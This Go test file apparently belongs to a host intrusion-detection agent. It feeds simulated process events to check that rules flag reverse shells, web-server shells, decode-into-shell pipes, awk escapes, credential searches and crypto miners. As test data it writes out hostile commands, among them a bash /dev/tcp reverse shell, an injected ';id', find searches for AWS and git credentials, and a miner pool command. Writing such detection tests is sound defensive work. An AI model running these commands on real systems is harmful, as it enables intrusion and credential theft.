package rules

import (
	"net/netip"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"

	"github.com/Funkevi/nightjar/internal/container"
	"github.com/Funkevi/nightjar/internal/event"
	"github.com/Funkevi/nightjar/internal/proctree"
)

// harness runs events through the same tree -> builder -> engine path as the
// agent, with the shipped rule set.
type harness struct {
	t      *testing.T
	tree   *proctree.Tree
	b      *Builder
	e      *Engine
	now    time.Time
	alerts []*Alert
}

func newHarness(t *testing.T) *harness {
	_, me, _, _ := runtime.Caller(0)
	f, err := Load(filepath.Join(filepath.Dir(me), "..", "..", "rules"))
	if err != nil {
		t.Fatal(err)
	}
	rs, errs := f.Compile()
	if len(errs) > 0 {
		t.Fatal(errs)
	}
	_, names, err := f.KernelWatches()
	if err != nil {
		t.Fatal(err)
	}
	tree := proctree.New(time.Minute)
	tree.HostMntNs, tree.HostPidNs = 4026531841, 4026531836
	return &harness{t: t, tree: tree, e: NewEngine(rs, tree), now: time.Unix(1_800_000_000, 0),
		b: &Builder{Tree: tree, Containers: func(uint64) *container.Info { return nil }, Watches: names}}
}

func (h *harness) feed(ev *event.Event) []*Alert {
	h.now = h.now.Add(10 * time.Millisecond)
	ev.Time = h.now
	if ev.MntNs == 0 {
		ev.MntNs = h.tree.HostMntNs
	}
	if ev.PidNs == 0 {
		ev.PidNs = h.tree.HostPidNs
	}
	p := h.tree.Apply(ev)
	if !h.e.Interested(ev.Type) {
		return nil
	}
	out := h.e.Process(h.b.Build(ev, p, h.e.NeedSiblings(ev.Type)))
	h.alerts = append(h.alerts, out...)
	return out
}

func (h *harness) exec(pid, ppid uint32, comm, exe string, args ...string) []*Alert {
	return h.feed(&event.Event{Type: event.Exec, Pid: pid, Tid: pid, PPid: ppid, Comm: comm,
		Exec: &event.ExecData{Filename: exe, Exe: exe, Args: append([]string{comm}, args...)}})
}

func (h *harness) fork(parent, child uint32, comm string) {
	h.feed(&event.Event{Type: event.Fork, Pid: parent, Tid: parent, Comm: comm, Fork: &event.ForkData{Child: child}})
}

func ids(as []*Alert) string {
	var s []string
	for _, a := range as {
		s = append(s, a.RuleID)
	}
	return strings.Join(s, ",")
}

func has(as []*Alert, id string) *Alert {
	for _, a := range as {
		if a.RuleID == id {
			return a
		}
	}
	return nil
}

// connect -> dup2(sock, 0) -> fork -> exec /bin/sh with a socket on stdin must
// come out as one NJ-RSH-004 alert carrying all three steps.
func TestReverseShellChain(t *testing.T) {
	h := newHarness(t)
	h.exec(1000, 1, "python3", "/usr/bin/python3.12", "-c", "...")
	h.feed(&event.Event{Type: event.Connect, Pid: 1000, Tid: 1000, PPid: 1, Comm: "python3",
		Connect: &event.ConnectData{FD: 3, Family: "inet", SockType: "stream", Addr: netip.MustParseAddr("10.9.8.7"), Port: 4444}})
	h.feed(&event.Event{Type: event.Dup, Pid: 1000, Tid: 1000, PPid: 1, Comm: "python3",
		Dup: &event.DupData{OldFD: 3, NewFD: 0, Inet: true, Peer: "10.9.8.7:4444"}})
	h.fork(1000, 1001, "python3")
	sock := event.FDKind(3)
	got := h.feed(&event.Event{Type: event.Exec, Pid: 1001, Tid: 1001, PPid: 1000, Comm: "sh",
		Exec: &event.ExecData{Filename: "/bin/sh", Exe: "/usr/bin/dash", Args: []string{"/bin/sh", "-i"},
			FD: [3]event.FDKind{sock, sock, sock}, StdinPeer: "10.9.8.7:4444"}})

	a := has(h.alerts, "NJ-RSH-004")
	if a == nil {
		t.Fatalf("no chain alert; got %s", ids(h.alerts))
	}
	if len(a.Chain) != 3 {
		t.Fatalf("chain has %d steps, want 3: %+v", len(a.Chain), a.Chain)
	}
	if has(got, "NJ-RSH-001") == nil {
		t.Errorf("shell with socket stdin not flagged on exec; got %s", ids(got))
	}
	if !strings.Contains(a.Process.Ancestry, "python3(1000)") {
		t.Errorf("ancestry %q lacks the parent", a.Process.Ancestry)
	}
}

// The chain must not fire when the shell is not a descendant of the process
// that made the connection.
func TestChainNeedsLineage(t *testing.T) {
	h := newHarness(t)
	h.exec(2000, 1, "python3", "/usr/bin/python3.12")
	h.feed(&event.Event{Type: event.Connect, Pid: 2000, Tid: 2000, PPid: 1, Comm: "python3",
		Connect: &event.ConnectData{FD: 3, Family: "inet", SockType: "stream", Addr: netip.MustParseAddr("10.9.8.7"), Port: 443}})
	h.feed(&event.Event{Type: event.Dup, Pid: 2000, Tid: 2000, PPid: 1, Comm: "python3",
		Dup: &event.DupData{OldFD: 3, NewFD: 0, Inet: true, Peer: "10.9.8.7:443"}})
	h.exec(3000, 1, "sh", "/usr/bin/dash", "-c", "true") // unrelated shell
	if a := has(h.alerts, "NJ-RSH-004"); a != nil {
		t.Fatalf("chain fired across unrelated processes: %+v", a.Chain)
	}
}

// A shell under a web server is flagged; the same shell under sshd is not.
func TestWebServerShell(t *testing.T) {
	h := newHarness(t)
	h.exec(10, 1, "apache2", "/usr/sbin/apache2", "-DFOREGROUND")
	h.fork(10, 11, "apache2")
	got := h.exec(11, 10, "sh", "/usr/bin/dash", "-c", "ping -c 1 127.0.0.1;id")
	if has(got, "NJ-WEB-001") == nil {
		t.Fatalf("shell under apache2 not flagged; got %s", ids(got))
	}

	h2 := newHarness(t)
	h2.exec(20, 1, "sshd", "/usr/sbin/sshd", "-D")
	h2.fork(20, 21, "sshd")
	if got := h2.exec(21, 20, "bash", "/usr/bin/bash"); has(got, "NJ-WEB-001") != nil {
		t.Fatalf("login shell under sshd flagged as web shell")
	}
}

// Identical alerts inside the dedupe window are suppressed.
func TestDedupe(t *testing.T) {
	h := newHarness(t)
	h.exec(10, 1, "apache2", "/usr/sbin/apache2")
	for i := uint32(0); i < 5; i++ {
		h.fork(10, 100+i, "apache2")
		h.exec(100+i, 10, "sh", "/usr/bin/dash", "-c", "id")
	}
	n := 0
	for _, a := range h.alerts {
		if a.RuleID == "NJ-WEB-001" {
			n++
		}
	}
	if n != 1 {
		t.Fatalf("NJ-WEB-001 fired %d times, want 1 (deduped)", n)
	}
}

// A host process in its own mount namespace (systemd PrivateTmp, snap,
// unshare -m) is not "in a container".
func TestPrivateMountNsIsNotContainer(t *testing.T) {
	h := newHarness(t)
	h.exec(50, 1, "unshare", "/usr/bin/unshare", "-m", "/usr/bin/snap", "auto-import")
	got := h.feed(&event.Event{Type: event.Syscall, Pid: 50, Tid: 50, PPid: 1, Comm: "unshare", MntNs: 4026532999,
		Sys: &event.SysData{Name: "unshare", Flags: []string{"CLONE_NEWNS"}}})
	if a := has(got, "NJ-ESC-007"); a != nil {
		t.Fatalf("host unshare -m flagged as container namespace change: %s", a.Message)
	}
	// The same syscall from a process in another PID namespace is flagged.
	got = h.feed(&event.Event{Type: event.Syscall, Pid: 60, Tid: 60, PPid: 1, Comm: "unshare", PidNs: 4026533000,
		Sys: &event.SysData{Name: "unshare", Flags: []string{"CLONE_NEWNS"}}})
	if has(got, "NJ-ESC-007") == nil {
		t.Fatalf("unshare in a container not flagged; got %s", ids(got))
	}
}

// `echo … | base64 -d | sh`: the shell's stdin is a pipe and its sibling is base64.
func TestDecodedPayloadIntoShell(t *testing.T) {
	h := newHarness(t)
	h.exec(70, 1, "bash", "/usr/bin/bash")
	h.fork(70, 71, "bash")
	h.exec(71, 70, "base64", "/usr/bin/base64", "-d")
	h.fork(70, 72, "bash")
	got := h.feed(&event.Event{Type: event.Exec, Pid: 72, Tid: 72, PPid: 70, Comm: "sh",
		Exec: &event.ExecData{Filename: "/bin/sh", Exe: "/usr/bin/dash", Args: []string{"sh"},
			FD: [3]event.FDKind{2, 4, 4}}})
	if has(got, "NJ-EVA-004") == nil {
		t.Fatalf("decode-into-shell not flagged; got %s", ids(got))
	}
	// A shell reading a pipe with an ordinary sibling is fine.
	h2 := newHarness(t)
	h2.exec(80, 1, "bash", "/usr/bin/bash")
	h2.fork(80, 81, "bash")
	h2.exec(81, 80, "cat", "/usr/bin/cat", "script.sh")
	h2.fork(80, 82, "bash")
	got = h2.feed(&event.Event{Type: event.Exec, Pid: 82, Tid: 82, PPid: 80, Comm: "sh",
		Exec: &event.ExecData{Filename: "/bin/sh", Exe: "/usr/bin/dash", Args: []string{"sh"},
			FD: [3]event.FDKind{2, 4, 4}}})
	if has(got, "NJ-EVA-004") != nil {
		t.Fatalf("cat | sh flagged as decoded payload")
	}
}

// awk 'BEGIN {system("/bin/sh")}' yields a bare shell under awk (directly or via sh -c).
func TestShellEscape(t *testing.T) {
	h := newHarness(t)
	h.exec(90, 1, "awk", "/usr/bin/mawk", "BEGIN {system(\"/bin/sh\")}")
	h.fork(90, 91, "awk")
	h.exec(91, 90, "sh", "/usr/bin/dash", "-c", "/bin/sh")
	h.fork(91, 92, "sh")
	got := h.exec(92, 91, "sh", "/usr/bin/dash")
	if a := has(got, "NJ-EXE-007"); a == nil {
		t.Fatalf("shell escape via awk not flagged; got %s", ids(got))
	} else if !strings.Contains(a.Message, "awk") {
		t.Errorf("message %q lacks the escaping program", a.Message)
	}
	// awk running a command through sh -c is normal scripting.
	h2 := newHarness(t)
	h2.exec(95, 1, "awk", "/usr/bin/mawk", "{system(\"echo \" $1)}")
	h2.fork(95, 96, "awk")
	if got := h2.exec(96, 95, "sh", "/usr/bin/dash", "-c", "echo x"); has(got, "NJ-EXE-007") != nil {
		t.Fatalf("sh -c from awk flagged as a shell escape")
	}
}

func TestRawSocket(t *testing.T) {
	h := newHarness(t)
	h.exec(100, 1, "python3", "/usr/bin/python3.12")
	got := h.feed(&event.Event{Type: event.Syscall, Pid: 100, Tid: 100, PPid: 1, Comm: "python3",
		Sys: &event.SysData{Name: "socket_raw", Args: [3]uint64{17, 3, 768}}})
	if has(got, "NJ-NET-001") == nil {
		t.Fatalf("AF_PACKET socket not flagged; got %s", ids(got))
	}
	h.exec(101, 1, "ping", "/usr/bin/ping", "-c1", "10.0.0.1")
	got = h.feed(&event.Event{Type: event.Syscall, Pid: 101, Tid: 101, PPid: 1, Comm: "ping",
		Sys: &event.SysData{Name: "socket_raw", Args: [3]uint64{2, 3, 1}}})
	if has(got, "NJ-NET-001") != nil {
		t.Fatalf("ping's raw ICMP socket flagged")
	}
}

// awk 'BEGIN {system("/bin/sh &")}': the sh -c wrapper exits at once, so the
// inner shell may be reparented before it execs. The wrapper alone must alert.
func TestShellEscapeWrapper(t *testing.T) {
	h := newHarness(t)
	h.exec(110, 1, "awk", "/usr/bin/mawk", "BEGIN {system(\"/bin/sh &\")}")
	h.fork(110, 111, "awk")
	if got := h.exec(111, 110, "sh", "/usr/bin/dash", "-c", "/bin/sh &"); has(got, "NJ-EXE-007") == nil {
		t.Fatalf("sh -c \"/bin/sh &\" under awk not flagged; got %s", ids(got))
	}
}

func TestCredentialSearch(t *testing.T) {
	h := newHarness(t)
	h.exec(120, 1, "bash", "/usr/bin/bash")
	for i, args := range [][]string{
		{"/", "-path", "*/.aws/credentials", "-type", "f"},
		{"/", "-name", ".git-credentials", "-type", "f"},
		{"/", "-name", "*.pem", "-type", "f"},
		{"/home", "-maxdepth", "6", "-name", ".env*", "-type", "f"},
	} {
		h.fork(120, uint32(121+i), "bash")
		if got := h.exec(uint32(121+i), 120, "find", "/usr/bin/find", args...); has(got, "NJ-CRD-003") == nil {
			t.Errorf("find %v not flagged; got %s", args, ids(got))
		}
	}
	h.fork(120, 130, "bash")
	if got := h.exec(130, 120, "find", "/usr/bin/find", ".", "-name", "*.go", "-newer", "go.mod"); has(got, "NJ-CRD-003") != nil {
		t.Errorf("ordinary find flagged as a credential search")
	}
	h.fork(120, 131, "bash")
	if got := h.exec(131, 120, "find", "/usr/bin/find", "/usr/bin", "-perm", "-4000"); has(got, "NJ-DIS-001") == nil {
		t.Errorf("SUID reconnaissance not flagged; got %s", ids(got))
	}
	h.fork(120, 132, "bash")
	if got := h.exec(132, 120, "find", "/usr/bin/find", ".", "-perm", "644"); has(got, "NJ-DIS-001") != nil {
		t.Errorf("find -perm 644 flagged as SUID reconnaissance")
	}
}

// Found by the benign run: apt's debconf pre-configuration reads /etc/shadow,
// and dockerd opens AF_PACKET sockets when it wires up container networks.
func TestBenignRunExclusions(t *testing.T) {
	h := newHarness(t)
	h.exec(140, 1, "apt-get", "/usr/bin/apt-get", "install", "-y", "curl")
	h.fork(140, 141, "apt-get")
	h.exec(141, 140, "sh", "/usr/bin/dash", "-c", "/usr/sbin/dpkg-preconfigure --apt")
	h.fork(141, 142, "sh")
	h.exec(142, 141, "dpkg-preconfigu", "/usr/bin/perl", "/usr/sbin/dpkg-preconfigure", "--apt")
	got := h.open(142, 141, "dpkg-preconfigu", "/etc/shadow")
	if has(got, "NJ-CRD-001") != nil {
		t.Errorf("apt's dpkg-preconfigure flagged for reading /etc/shadow")
	}
	h.exec(150, 1, "python3", "/usr/bin/python3.12")
	got = h.open(150, 1, "python3", "/etc/shadow")
	if has(got, "NJ-CRD-001") == nil {
		t.Errorf("python3 reading /etc/shadow not flagged; got %s", ids(got))
	}
	h.exec(160, 1, "dockerd", "/usr/bin/dockerd", "-H", "fd://")
	got = h.feed(&event.Event{Type: event.Syscall, Pid: 160, Tid: 160, PPid: 1, Comm: "dockerd",
		Sys: &event.SysData{Name: "socket_raw", Args: [3]uint64{17, 3, 768}}})
	if has(got, "NJ-NET-001") != nil {
		t.Errorf("dockerd's packet socket flagged")
	}
}

// open feeds a read of a watched path, resolving its kernel watch id.
func (h *harness) open(pid, ppid uint32, comm, watch string) []*Alert {
	for id, w := range h.b.Watches {
		if w == watch {
			return h.feed(&event.Event{Type: event.Open, Pid: pid, Tid: pid, PPid: ppid, Comm: comm,
				Open: &event.OpenData{Path: watch, Watched: true, WatchID: id}})
		}
	}
	h.t.Fatalf("%s is not a watch entry", watch)
	return nil
}

// Found while recording the demo: the miner's pool URL also appears in the
// command lines of the shell and docker CLI that launch it. Only the process
// that actually runs with those arguments should alert.
func TestMinerArgsOnlyOnTheMiner(t *testing.T) {
	h := newHarness(t)
	h.exec(170, 1, "bash", "/usr/bin/bash")
	h.fork(170, 171, "bash")
	got := h.exec(171, 170, "bash", "/usr/bin/bash", "-c", "docker exec v sh -c '/tmp/kworkerd -o stratum+tcp://pool:3333'")
	h.fork(171, 172, "bash")
	got = append(got, h.exec(172, 171, "docker", "/usr/bin/docker", "exec", "v", "sh", "-c", "/tmp/kworkerd -o stratum+tcp://pool:3333")...)
	if has(got, "NJ-MIN-001") != nil {
		t.Fatalf("launcher flagged as the miner")
	}
	h.fork(170, 173, "bash")
	if got := h.exec(173, 170, "kworkerd", "/tmp/kworkerd", "-o", "stratum+tcp://pool:3333"); has(got, "NJ-MIN-001") == nil {
		t.Fatalf("renamed miner not flagged; got %s", ids(got))
	}
}

// A bash /dev/tcp reverse shell to port 4444 is a reverse shell, not a miner.
func TestPoolPortIgnoresShells(t *testing.T) {
	h := newHarness(t)
	h.exec(180, 1, "bash", "/usr/bin/bash", "-c", "bash -i >& /dev/tcp/10.0.0.9/4444 0>&1")
	got := h.feed(&event.Event{Type: event.Connect, Pid: 180, Tid: 180, PPid: 1, Comm: "bash",
		Connect: &event.ConnectData{Family: "inet", SockType: "stream", Addr: netip.MustParseAddr("10.0.0.9"), Port: 4444}})
	if has(got, "NJ-MIN-002") != nil {
		t.Fatalf("shell connecting to 4444 flagged as mining")
	}
	h.exec(181, 1, "kworkerd", "/tmp/kworkerd")
	got = h.feed(&event.Event{Type: event.Connect, Pid: 181, Tid: 181, PPid: 1, Comm: "kworkerd",
		Connect: &event.ConnectData{Family: "inet", SockType: "stream", Addr: netip.MustParseAddr("10.0.0.9"), Port: 3333}})
	if has(got, "NJ-MIN-002") == nil {
		t.Fatalf("dropped binary connecting to a pool port not flagged; got %s", ids(got))
	}
}
